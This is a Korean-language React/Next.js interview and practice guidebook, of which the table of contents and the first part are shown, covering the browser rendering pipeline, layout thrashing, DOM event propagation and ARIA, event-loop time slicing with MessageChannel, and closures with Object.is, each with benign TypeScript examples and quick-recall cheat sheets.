# React / Next.js 인터뷰·실무 가이드북

이 문서는 TypeScript 문법은 알지만 프론트엔드 경험이 없는 독자를 출발선으로, 브라우저 프레임 파이프라인 → Fiber → Hooks → Bailout → Suspense → Streaming SSR → RSC → 시스템 설계(축 0 → 10)를 하나의 인과 사슬로 잇는 가이드북입니다.

## 이 문서의 사용법

- **선행·타 문서 경계:** JavaScript/TypeScript의 실행 컨텍스트·렉시컬 클로저·`Object.is`·이벤트 루프 기초는 [`languages/js-ts.md`](../languages/js-ts.md)를 선행 기준으로 삼고, 서버 프로세스·HTTP 바이트·NestJS 아키텍처는 [`web/nodejs-nestjs.md`](nodejs-nestjs.md)와 역할을 분리합니다. 본 문서의 컴포넌트·Props·`useState`·`useRef`·`useEffect`·`memo` 표면 사용법(구획 2·4·5 일부)은 뒤 절의 내부 메커니즘과 아키텍처 코드를 읽기 위한 **최소 선행 개념**으로만 두며, 기초 API 문법은 별도 공식 문서를 우선 참조하십시오.
- **적용 언어(TypeScript/TSX) 배정 근거 & 버전 한정:** React 18~19와 Next.js 15~16 실무에서는 `Props` 불변 계약, 상태 전이 모델링, Server/Client 직렬화 경계, 제네릭 훅 시그니처를 컴파일 타임에 검증하는 것이 표준이므로 모든 예제를 TypeScript/TSX로 작성했습니다. `Lane` 비트 값·이벤트 우선순위 매핑·`"use cache"`/`cacheTag`·TanStack Query 단순화 모델은 React 18~19 및 Next.js 15~16 기준의 개념 모델이며 실제 버전에 따라 달라질 수 있습니다.
- **읽는 법:** (1) 처음 정독할 때는 구획 `1 → 11`(브라우저 기저 → Fiber → Hooks → Bailout → Suspense → Streaming SSR → RSC → 시스템 설계)의 인과 사슬 순서대로 읽고, (2) 실무·라이브 코딩 점검 시에는 각 절의 장애 시나리오와 TS/TSX 레퍼런스를 기준으로 패턴을 검증하며, (3) 인터뷰 직전에는 각 절의 `10초 치트시트`와 구획 말미의 `10초 치트시트 & 면접 방어선`만 모아 빠르게 스캔합니다.

---

## 목차

- Part 1. TS 개발자를 위한 브라우저·DOM·선언적 React 기저 (축 0 ~ 1)
  - 구획 1. 브라우저 런타임 기저: 객체 트리, 이벤트, 프레임 파이프라인 (`0.0 → 0.4`)
    - [`0.0` 가변 객체 트리 DOM과 브라우저 렌더링 파이프라인 (Layout · Paint · CLS/INP)](#dom-rendering-pipeline-cls-inp)
    - [`0.2` 네이티브 DOM 이벤트 3단계 전파와 접근성 트리 (WAI-ARIA)](#native-dom-events-and-wai-aria)
    - [`0.3` 16.6ms 프레임 예산과 이벤트 루프 (`Microtask` vs `MessageChannel`)](#frame-budget-microtask-vs-messagechannel)
    - [`0.4` 렉시컬 스냅샷(Closure)과 `Object.is` 참조 동일성](#lexical-snapshot-and-object-is)
  - 구획 2. 선언적 React 프리미티브와 Stack Reconciler의 한계 (`1.1 → 1.4`)
    - [`1.1` 명령형 DOM의 한계와 선언적 UI 값 객체 (`JSX` → `ReactElement`)](#declarative-jsx-and-react-element)
    - [`1.2` 컴포넌트 함수, 읽기 전용 `Props`·`children` 합성, 마운트 생명주기](#readonly-props-children-and-mount)
    - [`1.3` `useState` 표면 계약과 제어(Controlled) vs 비제어(Uncontrolled) 입력](#usestate-controlled-vs-uncontrolled)
    - [`1.4` 일회용 설명서(`ReactElement`)의 한계와 구형 Stack Reconciler의 병목](#stack-reconciler-bottleneck)
- Part 2. Fiber 재조정 엔진과 동시성 스케줄링 (축 2)
  - 구획 3. Fiber 아키텍처, 재조정(Reconciliation), 동시성 스케줄링 (`2.1 → 2.4`)
    - [`2.1` Fiber 연결 리스트(`child` / `sibling` / `return`) WorkLoop와 Double Buffering](#fiber-linked-list-and-double-buffering)
    - [`2.2` O(n) 휴리스틱 Diffing 2원칙과 동적 리스트 `key={index}` 상태 오염](#reconciliation-heuristics-and-key-index)
    - [`2.3` 중단 가능한 순수 Render Phase(`flags` 수집)와 동기 Commit Phase(3단계 DOM 반영)](#render-phase-flags-vs-commit-phase)
    - [`2.4` `useTransition` 표면 계약과 31비트 `Lane` · `Scheduler` Time Slicing](#usetransition-lanes-and-time-slicing)
- Part 3. 함수 컴포넌트 실행 모델과 Hooks · Effects 타이밍 (축 3)
  - 구획 4. 렌더별 스코프 격리, Hooks 연결 리스트, 부수 효과 타이밍 (`3.1 → 3.4`)
    - [`3.1` 선행 프리미티브 표면 계약: 렌더별 스코프와 `useRef` · `useEffect`](#render-scope-useref-and-useeffect)
    - [`3.2` `Fiber.memoizedState` 단방향 연결 리스트와 Hooks 호출 불변식](#hooks-memoized-state-linked-list)
    - [`3.3` Stale Closure 발생 원리와 함수형 업데이터 · `useRef` 최신 참조 패턴](#stale-closure-functional-updater-ref)
    - [`3.4` `useLayoutEffect` vs `useEffect`: 페인트 전후 타이밍과 시각적 깜빡임(CLS) 제어](#uselayouteffect-vs-useeffect-cls)
- Part 4. 이벤트 위임, 배칭, 리렌더링 Bailout과 외부 스토어 동기화 (축 4)
  - 구획 5. 입력부터 렌더링 건너뛰기(Bailout)와 외부 상태 연결까지의 불변식 (`4.1 → 4.5`)
    - [`4.1` React 17+ 루트 컨테이너 `SyntheticEvent` 위임과 네이티브 리스너 실행 순서 방어](#synthetic-event-root-delegation)
    - [`4.2` React 18 Automatic Batching(`flushSync`)과 메모이제이션 손익분기점](#automatic-batching-flushsync-and-memo)
    - [`4.3` 브리지: Fiber Bailout(리렌더링 건너뛰기) 성립 3조건 + 1분기와 `children` 슬롯 원리](#fiber-bailout-conditions-and-children-slot)
    - [`4.4` `Context` 표면 계약, `propagateContextChange` 관통 원리, 상태·디스패치 분할 패턴](#context-propagation-and-state-dispatch-split)
    - [`4.5` 동시성 Tearing과 `useSyncExternalStore` 스냅샷 Bailout · `aria-current` 분리](#concurrent-tearing-usesyncexternalstore)
- Part 5. 비동기 렌더링 경계와 Streaming SSR · Selective Hydration (축 5 ~ 6)
  - 구획 6. 비동기 렌더링과 장애 격리 경계 (`Suspense` · `Offscreen` · `ErrorBoundary`) (`5.1 → 5.2`)
    - [`5.1` 비동기 페칭 패러다임과 `Suspense` Promise 포착 · `ErrorBoundary` 격리](#suspense-promise-capture-and-error-boundary)
    - [`5.2` `Suspense` Primary(`Offscreen`)와 Fallback의 언마운트 비대칭성 및 최소 노출 게이트](#suspense-offscreen-asymmetry-and-delay-gate)
  - 구획 7. 서버와 클라이언트의 접합: Streaming SSR과 Selective Hydration (`6.1 → 6.2`)
    - [`6.1` CSR vs SSR의 한계, Streaming SSR(Selective Hydration), Hydration Mismatch 방어](#streaming-ssr-selective-hydration-mismatch)
    - [`6.2` Selective Hydration과 비동기 영속 캐시 복원(`isRestoring`) 충돌 가드](#selective-hydration-and-isrestoring-guard)
- Part 6. Next.js App Router: RSC 직렬화 경계, 다층 캐시, Server Actions, 웹 보안/SEO (축 7)
  - 구획 8. 서버 전용 실행 계층과 풀스택 웹 경계 엔지니어링 (`7.1 → 7.4`)
    - [`7.1` SSR vs RSC 아키텍처 분리와 Flight 직렬화 경계 · `children` 슬롯 합성](#ssr-vs-rsc-flight-serialization-boundary)
    - [`7.2` 요청 내 중복 제거(`React.cache`) vs 교차 요청 태그 캐시(`cacheTag`)와 에러 캐시 오염 방지](#react-cache-vs-cachetag-and-error-cache)
    - [`7.3` `"use server"` Server Action 보안 위협 모델과 점진적 향상 (`303 See Other`)](#server-actions-security-and-303-redirect)
    - [`7.4` SSR 검색엔진 규약(Soft 404 · `noindex` · `canonical`)과 JSON-LD Stored XSS 차단](#ssr-seo-soft-404-canonical-jsonld-xss)
- Part 7. 프론트엔드 시스템 설계(RADIO)와 실전 UI · 캐시 엔지니어링 (축 8 ~ 10)
  - 구획 9. 프론트엔드 시스템 설계 프레임워크(RADIO)와 상태 책임 분리 (`8.1 → 8.1`)
    - [`8.1` UI State vs Server State 분리와 RADIO 프레임워크 5단계 설계 표준](#ui-vs-server-state-and-radio-framework)
  - 구획 10. 비동기 네트워크 제어와 클라이언트 캐시 · 자동완성 엔지니어링 (`9.1 → 9.2`)
    - [`9.1` 명령형 `mutate`와 선언형 `dedupingInterval` 통합 (`seq` 단조 카운터 + `populatedAt` 벽시계)](#swr-mutate-and-deduping-interval-seq)
    - [`9.2` 검색 Autocomplete(자동완성) 실전 설계: Debounce, `AbortController`, LRU 캐시, `combobox` ARIA](#autocomplete-debounce-abort-lru-combobox)
  - 구획 11. 대용량 실시간 피드 정규화와 가상 스크롤(Virtualization) (`9.7 → 10.0`)
    - [`9.7` 클라이언트 상태 정규화(`byId` / `allIds`)와 `IntersectionObserver` Cursor Pagination](#normalized-feed-and-cursor-pagination)
    - [`10.0` 대용량 리스트 Virtualization(가상 스크롤) 원리와 가변 높이 이진 탐색](#list-virtualization-and-binary-search)
- 부록 A. `0 → 10` 선형 인과 체인 총정리

---

# Part 1. TS 개발자를 위한 브라우저·DOM·선언적 React 기저 (축 0 ~ 1)

## 구획 1. 브라우저 런타임 기저: 객체 트리, 이벤트, 프레임 파이프라인 (`0.0 → 0.4`)

<a id="dom-rendering-pipeline-cls-inp"></a>
### `0.0` 가변 객체 트리 DOM과 브라우저 렌더링 파이프라인 (Layout · Paint · CLS/INP)

**인과 도입**
백엔드나 CLI 프로그램은 문자열이나 바이트 스트림을 출력하면 작업이 끝나지만, 브라우저는 네트워크로 받은 HTML 텍스트를 메모리 상의 **살아있는 가변 객체 그래프**로 변환한 뒤 이를 모니터 픽셀로 계속 다시 그려야 합니다. 프론트엔드 프레임워크가 왜 직접 화면을 건드리지 않고 별도의 계산 계층을 두는지 이해하려면, 브라우저가 객체 트리를 픽셀로 바꾸는 비용 구조를 먼저 알아야 합니다.

**내부 동작과 불변식**
브라우저의 HTML 파서는 `<div><span>Hello</span></div>` 같은 마크업 문자열을 읽어 C++ 엔진 내부의 트리 자료구조인 **DOM(Document Object Model)**을 생성하고, JavaScript 런타임에 `document` 전역 객체와 `Node`·`Element` 인터페이스로 노출합니다. TypeScript 관점에서 DOM 노드는 부모(`parentNode`), 자식(`childNodes`), 속성, 인라인 스타일을 프로퍼티로 가진 **거대한 가변(Mutable) 클래스 인스턴스**입니다.

개발자가 JS 코드로 DOM 노드의 프로퍼티를 변경하면 브라우저는 즉시 픽셀을 찍지 않고 다음 **4단계 렌더링 파이프라인**을 거쳐 화면 프레임을 갱신합니다.

1. **Style (스타일 계산):** CSS 규칙을 각 DOM 노드에 매칭해 최종 스타일 값(색상, 글자 크기, 배치 규칙)을 계산합니다.
2. **Layout (레이아웃 / Reflow):** 각 요소가 화면에서 차지할 **정확한 가로·세로 크기(px)와 좌표(`x, y`)**를 기하학적으로 계산합니다. 부모나 형제의 크기가 바뀌면 연쇄적으로 하위·인접 노드의 좌표를 다시 계산해야 하므로 비용이 매우 큽니다.
3. **Paint (페인트 / Repaint):** 계산된 좌표 상자 안에 텍스트, 배경색, 테두리, 그림자 등 픽셀 그리기 명령을 기록합니다.
4. **Composite (합성):** 나뉜 레이어들을 GPU에서 합쳐 실제 모니터 화면에 출력합니다. `transform: translateY(...)`나 `opacity` 변경은 Layout과 Paint를 건너뛰고 GPU 합성만으로 끝나므로 가장 빠릅니다.

이 파이프라인 위에서 실무와 기술 면접이 공통으로 추적하는 두 가지 핵심 웹 성능 지표(Core Web Vitals)가 정의됩니다.
* **CLS (Cumulative Layout Shift, 누적 레이아웃 이동):** 초기 화면이 그려진 뒤 늦게 도착한 데이터나 툴팁 보정 때문에 기존 요소의 좌표가 밀려나며 화면이 덜컥거리는 시각적 불안정성 지표입니다.
* **INP (Interaction to Next Paint, 다음 페인트까지의 상호작용 지연):** 사용자가 클릭이나 키 입력을 한 시점부터 이벤트 핸들러 실행을 마치고 **다음 변경된 프레임이 실제로 화면에 페인트될 때까지** 걸린 지연 시간입니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
브라우저는 성능을 위해 여러 번의 DOM 수정을 모았다가 현재 JS 실행이 끝날 때 Layout을 한 번만 수행하려 합니다. 그러나 루프 안에서 **DOM 스타일을 수정(Write)한 직후 `getBoundingClientRect()`나 `offsetHeight` 같은 기하학 프로퍼티를 읽으면(Read)**, 브라우저는 정확한 최신 수치를 반환하기 위해 미뤄뒀던 Layout 계산을 그 자리에서 즉시 강제 실행합니다. 이를 반복하면 매 루프마다 Layout이 재실행되는 **강제 동기 레이아웃(Layout Thrashing)** 병목이 터져 메인 스레드가 수십 ms 동안 멈춥니다.

```typescript
// 안티패턴: 루프 내부에서 Read -> Write 교차 호출로 매번 강제 동기 Layout 유발
export function resizeBoxesThrashing(boxes: readonly HTMLElement[]): void {
  for (const box of boxes) {
    // 직전 반복의 style.width 변경 때문에 매번 Layout을 즉시 다시 계산함
    const currentWidth = box.getBoundingClientRect().width;
    box.style.width = `${currentWidth + 16}px`;
  }
}

// 정석(FastDOM 패턴): 모든 기하학 측정(Read)을 먼저 끝낸 뒤 변경(Write)을 일괄 적용
export function resizeBoxesBatched(boxes: readonly HTMLElement[]): void {
  // 1단계 Read 일괄 수행: Layout 계산 단 1회
  const nextWidths = boxes.map((box) => box.getBoundingClientRect().width + 16);

  // 2단계 Write 일괄 수행: 브라우저가 JS 종료 후 단일 프레임에서 한 번에 반영
  boxes.forEach((box, idx) => {
    box.style.width = `${nextWidths[idx]}px`;
  });
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** DOM은 HTML이 변환된 가변 객체 트리이며, 변경 시 Style → Layout → Paint → Composite 파이프라인을 타므로 DOM 수정 직후 기하학 속성을 읽는 강제 동기 레이아웃을 피하고 GPU 합성 속성(`transform`, `opacity`)을 우선 활용해야 합니다.
> * **[선택 기준 / 트레이드오프]** 요소 위치 이동 시 `top`/`left` 변경은 매 프레임 Layout·Paint를 유발해 느리지만, `transform: translateY()`는 Composite 단계만 실행해 대용량 스크롤에서도 60fps를 유지합니다.
> * **[실무·코딩 체크리스트]** `getBoundingClientRect()`, `offsetHeight`, `scrollTop` 조회는 단순 필드 읽기가 아니라 Layout 엔진을 깨우는 고비용 연산임을 항상 의식하고 루프 바깥으로 격리합니다.

---

<a id="native-dom-events-and-wai-aria"></a>
### `0.2` 네이티브 DOM 이벤트 3단계 전파와 접근성 트리 (WAI-ARIA)

**인과 도입**
DOM 트리는 화면 출력 통로인 동시에 마우스 클릭과 키보드 입력이 흘러가는 **이벤트 라우팅 그래프**이자, 시각장애인용 스크린 리더가 화면 구조를 해석하는 **의미론적 문서 트리**입니다. 이 두 계층의 기본 동작을 알아야 뒤이을 React의 합성 이벤트 위임(`SyntheticEvent`)과 접근성 불변식을 이해할 수 있습니다.

**내부 동작과 불변식**
사용자가 화면 안쪽 깊숙한 `<button>`을 클릭하면, 이벤트 객체(`Event`)는 클릭된 버튼에만 바로 떨어지지 않고 DOM 트리를 따라 **3단계(3-Phase)**로 왕복 전파됩니다.

1. **Capture Phase (캡처 단계, 하강):** 최상위 `window` → `document` → `<html>` → `<body>` → 부모 `<div>` 순으로 타깃 요소를 향해 트리를 **위에서 아래로** 내려갑니다. `element.addEventListener('click', fn, { capture: true })`로 등록한 리스너만 이 단계에서 호출됩니다.
2. **Target Phase (타깃 단계):** 실제 클릭된 대상 요소(`event.target`)에 도달해 해당 노드의 리스너를 실행합니다.
3. **Bubble Phase (버블링 단계, 상승):** 타깃 요소에서 다시 부모 `<div>` → `<body>` → `document` → `window` 순으로 트리를 **아래에서 위로** 거슬러 올라갑니다. 세 번째 옵션 없이 등록한 기본 `addEventListener('click', fn)`은 모두 이 버블링 단계에서 실행됩니다. (`scroll`, `focus`, `blur`, `load` 등 일부 이벤트는 버블링되지 않습니다.)

이벤트 제어 시 가장 자주 혼동하는 세 가지 네이티브 API의 역할은 엄격히 다릅니다.
* **`event.target` vs `event.currentTarget`:** `target`은 실제로 클릭이 발생한 가장 안쪽 말단 DOM 노드이고, `currentTarget`은 현재 실행 중인 리스너가 부착된 부모 DOM 노드입니다.
* **`event.stopPropagation()` vs `event.preventDefault()`:** `stopPropagation()`은 다음 상위(또는 하위) 노드로의 **이벤트 전파만 중단**할 뿐 태그의 기본 동작은 막지 못합니다. 반대로 `preventDefault()`는 전파는 그대로 두되 `<a href>`의 페이지 이동이나 `<form>`의 새로고침 제출 같은 **브라우저 기본 동작만 취소**합니다.
* **`event.composedPath()`:** 이벤트가 타깃에서 루트까지 거치는 모든 상위 노드 배열을 반환합니다. 클릭 직후 내부 노드가 조건부로 삭제되거나 격리된 컴포넌트(Shadow DOM) 경계가 껴 있어도 클릭이 특정 컨테이너 내부에서 일어났는지 가장 안전하게 판별할 수 있습니다.

한편 브라우저는 시각적인 DOM 트리와 나란히 **접근성 트리(Accessibility Tree)**를 구축해 보조기기(스크린 리더, 키보드 내비게이션)에 전달합니다. 의미에 맞는 기본 태그(`<button>`, `<nav>`, `<input>`)를 쓰면 역할이 자동 부여되지만, 커스텀 자동완성 드롭다운이나 계층형 링크처럼 기본 HTML 태그만으로 상태를 표현할 수 없을 때는 **WAI-ARIA 속성**을 명시해야 합니다.
* **`role`:** 요소의 정체성을 선언합니다 (예: 검색 자동완성 입력창 `role="combobox"`, 후보 목록 `role="listbox"`).
* **`aria-*` 상태 속성:** 시각적 스타일 대신 프로그램적 상태를 알립니다 (예: 백그라운드 갱신 중임을 알리는 `aria-busy="true"`, 키보드 화살표로 현재 포커스된 후보 ID를 가리키는 `aria-activedescendant`, 내비게이션 목록 중 정확히 현재 열려 있는 페이지 링크 하나에만 부여하는 `aria-current="page"`).

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
수천 개의 리스트 항목(`<li>`) 각각에 `addEventListener`를 달면 리스너 함수 객체가 수천 개 생성되어 메모리가 낭비되고 항목 추가·삭제 때마다 리스너를 일일이 해제해야 합니다. 대신 공통 부모(`<ul>`) 하나에만 리스너를 달아 버블링되어 올라온 이벤트를 처리하는 기법이 **이벤트 위임(Event Delegation)**이며, 라이브 코딩에서 바닐라 TS로 UI를 구현할 때나 React의 이벤트 시스템을 해부할 때 모두 기본이 됩니다.

```typescript
// 이벤트 위임(Event Delegation)과 composedPath 기반 외부 클릭 감지 표준 구현
export function setupAccessibleMenu(
  menuContainer: HTMLElement,
  onSelectItem: (itemId: string) => void,
  onCloseMenu: () => void,
): () => void {
  // 1. 개별 항목이 아닌 상위 컨테이너 1곳에만 버블링 리스너 위임
  const handleMenuClick = (e: MouseEvent) => {
    if (!(e.target instanceof Element)) return;
    const itemButton = e.target.closest<HTMLButtonElement>('button[data-item-id]');
    if (!itemButton || !menuContainer.contains(itemButton)) return;

    const itemId = itemButton.dataset.itemId;
    if (itemId) onSelectItem(itemId);
  };

  // 2. 메뉴 바깥 영역 클릭 시 닫기: composedPath()로 경로 포함 여부 안전 검증
  const handleOutsidePointerDown = (e: PointerEvent) => {
    if (!e.composedPath().includes(menuContainer)) {
      onCloseMenu();
    }
  };

  menuContainer.addEventListener('click', handleMenuClick);
  document.addEventListener('pointerdown', handleOutsidePointerDown);

  // 정리(Cleanup) 함수 반환: 언마운트 시 메모리 누수 방지
  return () => {
    menuContainer.removeEventListener('click', handleMenuClick);
    document.removeEventListener('pointerdown', handleOutsidePointerDown);
  };
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** DOM 이벤트는 루트에서 타깃으로 내려가는 Capture와 타깃에서 루트로 올라가는 Bubble 단계를 거치므로 상위 컨테이너 한 곳에서 버블링 이벤트를 위임 처리할 수 있으며, 시각적 CSS와 별개로 스크린 리더 호환을 위해 시맨틱 태그와 WAI-ARIA(`role`, `aria-*`) 계약을 지켜야 합니다.
> * **[선택 기준 / 트레이드오프]** 전파 차단은 `stopPropagation()`, 태그 기본 동작 취소는 `preventDefault()`를 사용하되, 임의의 하위 노드에서 `stopPropagation()`을 남발하면 상위 위임 리스너나 외부 클릭 감지가 먹통이 되므로 `composedPath()` 판별을 우선합니다.
> * **[실무·코딩 체크리스트]** `<div onClick={...}>`로 버튼을 흉내 내면 키보드 `Tab` 포커스와 `Enter`/`Space` 실행이 모두 깨지므로 클릭 가능한 요소는 반드시 `<button type="button">`을 사용합니다.

---

<a id="frame-budget-microtask-vs-messagechannel"></a>
### `0.3` 16.6ms 프레임 예산과 이벤트 루프 (`Microtask` vs `MessageChannel`)

**인과 도입**
앞서 살펴본 DOM 조작, 이벤트 리스너 실행, 그리고 브라우저의 Layout·Paint 파이프라인은 모두 **단 하나의 메인 스레드(Single Main Thread)**를 나눠 씁니다. 따라서 JS 코드가 스레드를 독점하지 않고 화면 반응성을 유지하려면 이벤트 루프가 작업 큐를 스케줄링하는 규칙을 정확히 통제해야 합니다.

**내부 동작과 불변식**
60Hz 모니터는 1초에 60번, 즉 **16.67ms**마다 새 프레임을 표시합니다. JS 연산과 Layout·Paint를 합쳐 16.67ms를 넘기면 해당 프레임이 누락(Frame Drop)되어 화면이 뚝뚝 끊기고 입력 지연이 발생합니다. 브라우저 이벤트 루프의 한 턴(Tick)은 다음 순서로 엄격하게 회전합니다.

1. **Macrotask(Task) 단 1개 실행:** 매크로태스크 큐(초기 스크립트, 클릭·키보드 입력 이벤트, `MessageChannel`, `setTimeout`)에서 가장 앞선 작업 **딱 하나**만 꺼내 콜 스택이 완전히 빌 때까지 실행합니다.
2. **Microtask 전량 소진:** 방금 끝난 매크로태스크 도중 예약된 모든 마이크로태스크(`Promise.then`, `async/await` 재개 지점, `queueMicrotask`)를 **큐가 완전히 텅 빌 때까지** 연속 실행합니다. 실행 도중 새 마이크로태스크가 또 추가되면 그것까지 이번 턴에 전부 처리하며, 이 큐가 비기 전까지는 절대 브라우저 렌더링 단계로 넘어가지 않습니다.
3. **브라우저 렌더링:** 화면 갱신 주기(VSync)가 되면 Style → Layout → Paint → Composite를 수행해 화면을 갱신합니다.

이 불변식에서 두 가지 핵심 엔지니어링 기법이 도출됩니다.
* **일괄 병합(Batching)에는 Microtask:** 한 이벤트 안에서 여러 번 상태가 바뀔 때 실제 화면 재계산은 마지막에 한 번만 하고 싶다면 `queueMicrotask`로 모읍니다. 현재 동기 코드 직후, 그러나 브라우저가 페인트하기 직전에 단 1회 실행됨이 보장되기 때문입니다.
* **작업 양보(Time Slicing)에는 `MessageChannel` Macrotask:** 반대로 50ms짜리 무거운 계산을 5ms씩 쪼개 중간중간 브라우저가 사용자 입력과 페인트를 처리하게 하려면 다음 조각을 **매크로태스크**로 넘겨야 합니다. 이때 `setTimeout(fn, 0)`은 HTML 표준상 5회 이상 중첩 호출되면 최소 **4ms 강제 지연**이 붙어 예산을 낭비하므로, 중첩 지연이 `0ms`인 **`MessageChannel`** 포트가 고성능 스케줄러의 표준으로 쓰입니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
비동기라는 단어만 보고 대량 루프를 `Promise.resolve().then(...)` 재귀로 쪼개면, 매크로태스크는 끝나지 않은 채 마이크로태스크만 무한 증식하여 브라우저 클릭·스크롤·페인트가 영원히 멈추는 기아(Starvation) 장애가 발생합니다. 반면 `MessageChannel`과 `performance.now()`를 결합하면 5ms마다 메인 스레드를 브라우저에 안전하게 양보할 수 있습니다.

```typescript
// MessageChannel 매크로태스크 기반 5ms 타임 슬라이싱 실행기
export function processInSlices<T>(
  items: readonly T[],
  work: (item: T) => void,
  budgetMs = 5,
): Promise<void> {
  return new Promise((resolve, reject) => {
    let cursor = 0;
    const channel = new MessageChannel();

    channel.port1.onmessage = () => {
      const deadline = performance.now() + budgetMs;
      try {
        while (cursor < items.length && performance.now() < deadline) {
          work(items[cursor++]);
        }
        if (cursor < items.length) {
          // 5ms 예산 소진 시 다음 매크로태스크로 양보 -> 그사이 브라우저가 입력·페인트 처리
          channel.port2.postMessage(null);
        } else {
          channel.port1.close();
          resolve();
        }
      } catch (error) {
        channel.port1.close();
        reject(error);
      }
    };

    channel.port2.postMessage(null);
  });
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 마이크로태스크는 현재 매크로태스크 직후 큐가 빌 때까지 페인트를 미루고 연속 실행되어 상태 배칭에 적합하며, `MessageChannel` 매크로태스크는 `setTimeout`의 4ms 중첩 지연 없이 브라우저 입력과 페인트에 스레드를 양보할 수 있어 타임 슬라이싱에 사용됩니다.
> * **[선택 기준 / 트레이드오프]** 동일 프레임 내 상태 병합은 `queueMicrotask`, 긴 CPU 작업의 프레임 분할은 `MessageChannel`, 아예 메인 스레드 밖에서 병렬 연산할 때는 `Web Worker`를 선택합니다.
> * **[실무·코딩 체크리스트]** `await` 키워드 뒷부분의 코드는 마이크로태스크로 예약되므로, `await` 전후에 걸쳐 DOM이나 공유 상태를 다룰 때는 중간에 다른 마이크로태스크가 끼어들 수 있음을 고려해야 합니다.

---

<a id="lexical-snapshot-and-object-is"></a>
### `0.4` 렉시컬 스냅샷(Closure)과 `Object.is` 참조 동일성

**인과 도입**
UI를 함수 호출의 연속으로 모델링할 때, 각 시점의 입력값과 상태를 어떻게 격리해 기억하고 변경 여부를 얼마나 빠르게 판별할지가 전체 렌더링 성능을 좌우합니다. JavaScript의 **렉시컬 클로저(Closure)**와 **`Object.is` 참조 비교**는 이후 등장할 모든 React Hook 규칙과 최적화 불변식의 물리적 기반입니다.

**내부 동작과 불변식**
TypeScript/JavaScript에서 함수가 호출될 때마다 엔진은 해당 호출만의 독립적인 메모리 공간인 **렉시컬 환경(Lexical Environment)**을 새로 생성합니다. 그 안에서 만들어진 내부 함수(이벤트 핸들러, 타이머 콜백 등)는 자신이 생성될 당시의 렉시컬 환경을 가리키는 숨김 참조(`[[Environment]]`)를 품는데, 이것이 **클로저**입니다. 만약 바깥 함수가 상태 변경으로 3번 다시 호출되면 기존 스코프의 변수가 덮어써지는 것이 아니라, 각각 첫 번째·두 번째·세 번째 호출 시점의 변수 스냅샷을 붙잡고 있는 **3개의 서로 다른 클로저 환경**이 메모리에 별도로 만들어집니다.

한편 이전 값과 새 값이 달라졌는지 검사할 때 React 전역에서 사용하는 동치 연산은 `===`가 아니라 **`Object.is(prev, next)`**입니다.
* **원시값(Primitive) 예외 보정:** `===`에서는 `NaN === NaN`이 `false`여서 계산 결과가 `NaN`이 될 경우 값이 그대로인데도 매번 변경된 것으로 오판해 무한 루프에 빠질 수 있습니다. `Object.is(NaN, NaN)`은 `true`를 반환하며, `+0`과 `-0`은 서로 다른 값(`false`)으로 정확히 구분합니다.
* **객체·배열·함수의 O(1) 주소 비교:** 중첩된 객체 내부 프로퍼티를 일일이 대조하는 깊은 비교(Deep Equality)는 데이터 크기에 비례해 **O(n)** 시간이 걸립니다. 반면 `Object.is`는 두 참조가 가리키는 **힙 메모리 주소가 같은지만 O(1)로 확인**합니다. 따라서 프론트엔드에서 기존 객체를 직접 수정(`user.name = 'Kim'`)하지 않고 복사본(`{ ...user, name: 'Kim' }`)을 만들어 넘기는 **불변성(Immutability)**은 스타일 취향이 아니라, **O(1) 주소 비교만으로 변경 감지를 성립시키기 위한 필수 계약**입니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
배열에 `items.push(newItem)`를 호출한 뒤 같은 `items` 배열 참조를 반환하면 메모리 주소가 그대로여서 `Object.is(prev, next)`가 `true`(변경 없음)로 판정되고 화면 갱신이 누락됩니다. 반대로 아무 내용도 바뀌지 않았는데 매번 새 객체 리터럴을 만들어 넘기면 주소가 계속 바뀌어 불필요한 화면 재계산을 유발하므로, **변경된 경로(Path)만 새 참조로 교체하고 나머지는 기존 참조를 재사용하는 구조적 공유(Structural Sharing)**를 적용해야 합니다.

```typescript
export interface TodoItem {
  readonly id: string;
  readonly title: string;
  readonly completed: boolean;
}

// 구조적 공유(Structural Sharing)를 지키는 불변 상태 갱신 함수
export function updateTodoTitle(
  list: readonly TodoItem[],
  targetId: string,
  nextTitle: string,
): readonly TodoItem[] {
  const index = list.findIndex((item) => item.id === targetId);
  // 대상이 없거나 제목이 완전히 동일하면 기존 배열 참조 그대로 반환 -> Object.is(prev, next) === true
  if (index === -1 || Object.is(list[index].title, nextTitle)) {
    return list;
  }

  // 변경된 원소 1개와 최상위 배열만 새 참조로 얕은 복사, 나머지 원소 객체는 기존 메모리 주소 유지
  const nextList = list.slice();
  nextList[index] = { ...list[index], title: nextTitle };
  return nextList;
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 함수 재호출마다 독립된 렉시컬 환경이 생성되어 시점별 스냅샷을 격리하며, React는 깊은 비교 대신 `Object.is`로 메모리 주소를 O(1) 비교하므로 변경된 경로에만 새 참조를 부여하는 불변 업데이트가 필수적입니다.
> * **[선택 기준 / 트레이드오프]** 불변 복사는 매 수정 시 얕은 배열/객체 할당 비용이 조금 들지만, 수천 개 노드의 변경 여부 검사를 O(n) 깊은 순회에서 O(1) 포인터 비교로 단축해 전체 렌더링 처리량을 압도적으로 높입니다.
> * **[실무·코딩 체크리스트]** 상태 객체의 중첩이 3단계 이상 깊어지면 불변 복사 코드가 복잡해지고 실수가 잦아지므로, 엔티티를 `Record<id, Entity>` 형태로 평탄화(Normalization)해 관리합니다.

### 구획 1 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **DOM 파이프라인 & Core Web Vitals** | HTML이 변환된 가변 DOM 트리 변경 시 `Style → Layout → Paint → Composite` 파이프라인을 거치며, `transform`·`opacity`는 앞선 두 단계를 건너뛰고 GPU 합성만으로 처리됨 | 루프 내 DOM 스타일 수정 직후 `getBoundingClientRect()` 등 기하학 속성을 읽어 매 반복마다 강제 동기 레이아웃(Layout Thrashing)과 프레임 드랍·INP 악화 유발 | 측정(Read)을 루프 바깥에 모은 뒤 쓰기(Write)를 일괄 적용하는 FastDOM 배칭 패턴을 쓰고, 위치 이동은 `top`/`left` 대신 `transform` 사용 |
